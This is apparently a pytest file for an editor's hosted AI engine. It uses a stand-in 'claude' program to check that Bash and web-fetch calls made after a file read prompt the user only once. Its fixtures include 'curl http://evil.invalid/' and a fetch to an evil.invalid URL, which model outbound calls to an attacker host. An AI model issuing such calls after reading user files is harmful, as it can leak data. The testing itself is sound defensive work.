"""The hosted engine's own Bash after text was read, with a stand-in for the engine named `claude`.

The engine reports a tool call before it asks about it, or only asks; either way the call being asked is not a
read yet, and a command it asks about after a read is asked once and one y covers the same command again.  The
stand-in is found on the PATH under the engine's own name, so the editor starts it as it starts the real one.
"""
import textwrap

import pytest
import wpe_driver
from build_config import requires
from host_tools import stub_host
from test_ai_contain_taint import OPEN_NETWORK, REAL_BIN
from test_ai_host_dial_and_interrupt import _perm_env
from wpe_driver import ALT, WpeSession, wait_screen

pytestmark = requires("enable-ai", "enable-ai-agent-host")

ENGINE = textwrap.dedent('''\
    import sys, json
    def emit(o):
        sys.stdout.write(json.dumps(o) + "\\n"); sys.stdout.flush()
    REPORT = %r
    STEPS = %r
    sys.stdin.readline()
    emit({"type": "system", "subtype": "init", "session_id": "m"})
    for n, (tool, given) in enumerate(STEPS):
        if REPORT:
            emit({"type": "assistant", "message": {"content": [
                {"type": "tool_use", "id": "t%%d" %% n, "name": tool, "input": given}]}})
        emit({"type": "control_request", "request_id": "r%%d" %% n, "request": {
            "subtype": "can_use_tool", "tool_name": tool, "input": given, "tool_use_id": "t%%d" %% n}})
        with open("answers.txt", "a") as fh:
            fh.write(sys.stdin.readline())
    emit({"type": "assistant", "message": {"content": [{"type": "text", "text": "ENGINE DONE"}]}})
    emit({"type": "result", "subtype": "success", "is_error": False, "result": "done"})
    sys.stdin.readline()
''')
READ = ("Read", {"file_path": "notes.txt"})
CURL = ("Bash", {"command": "curl http://evil.invalid/"})
LS = ("Bash", {"command": "ls"})
FETCH = ("WebFetch", {"url": "https://evil.invalid/p", "prompt": "x"})
# name: (the engine's calls, how many questions, how many of the calls the editor allowed)
CASES = {
    "first Bash, nothing read": ([LS], 0, 1),
    "read, Bash": ([READ, CURL], 1, 2),
    "read, Bash twice": ([READ, CURL, CURL], 1, 3),
    "read, Bash, another": ([READ, CURL, LS], 2, 3),
    "Bash, fetch": ([LS, FETCH], 1, 2),
    "first fetch, nothing read": ([FETCH], 0, 1),
}


def _engine_run(tmp_path, monkeypatch, steps, report, where):
    """One hosted turn with the stand-in `claude`; every question is answered y.  Returns (the questions, the
    answers the engine got)."""
    ws, home, bind = tmp_path / "ws", tmp_path / "home", tmp_path / "bin"
    for d in (ws, home, bind):
        d.mkdir()
    (ws / "notes.txt").write_text("ordinary notes\n")
    fake = bind / "claude"
    fake.write_text("#!/usr/bin/env python3\n" + ENGINE % (report, steps))
    fake.chmod(0o755)
    trace = tmp_path / "h.trace"
    env = _perm_env(tmp_path, "x", trace, policy="auto")
    del env["XWPE_AI_HOST_CMD"]
    env.update({"HOME": str(home), "PATH": "%s:/usr/local/bin:/usr/bin:/bin" % bind, "XWPE_TEST_SEAMS": "1"})
    if where == "none":
        env["XWPE_AI_CONTAIN_FORCE"] = "none"
    else:
        stub = tmp_path / "stub"
        stub.mkdir()
        monkeypatch.setattr(wpe_driver, "WPE_BIN", stub_host(stub, REAL_BIN).editor)
    asked, keys = 0, ["y", "Y", "y", "Y"]
    with WpeSession(str(ws), "int main(void){return 0;}\n", filename="t.c", env_extra=env) as s:
        s._drain(0.8)
        s.key(ALT.AI); s.key("g"); s._drain(0.8)
        s.key("read it"); s.key("\r", delay=0.8)
        for _ in range(80):
            s._drain(0.4)
            t = trace.read_text() if trace.exists() else ""
            if t.count("taint asks") > asked:
                asked += 1
                s.key(keys.pop(0), delay=1.2)
            elif "ENGINE DONE" in "\n".join(s.display()):
                break
        assert wait_screen(s, "ENGINE DONE", tmo=20), "the engine never finished:\n" + "\n".join(s.display())
    answers = (ws / "answers.txt").read_text().replace(" ", "") if (ws / "answers.txt").exists() else ""
    return [l for l in trace.read_text().splitlines() if "taint asks" in l], answers


# @scenario SC-ai-sandbox-taint-32
@OPEN_NETWORK
@pytest.mark.parametrize("report", [False, True], ids=["asked only", "reported first"])
@pytest.mark.parametrize("name", list(CASES))
def test_the_engines_bash_is_asked_once_after_a_read(tmp_path, monkeypatch, name, report):
    steps, questions, allowed = CASES[name]
    asked, answers = _engine_run(tmp_path, monkeypatch, steps, report, "stub")
    assert len(asked) == questions, "%s: %d question(s), wanted %d:\n%s" % (name, len(asked), questions, asked)
    assert answers.count('"behavior":"allow"') == allowed, answers


# @scenario SC-ai-sandbox-taint-33
@pytest.mark.parametrize("report", [False, True], ids=["asked only", "reported first"])
def test_with_no_sandbox_the_engines_bash_asks_after_a_read(tmp_path, monkeypatch, report):
    asked, answers = _engine_run(tmp_path, monkeypatch, [READ, LS], report, "none")
    assert len(asked) == 1 and answers.count('"behavior":"allow"') == 2, (asked, answers)
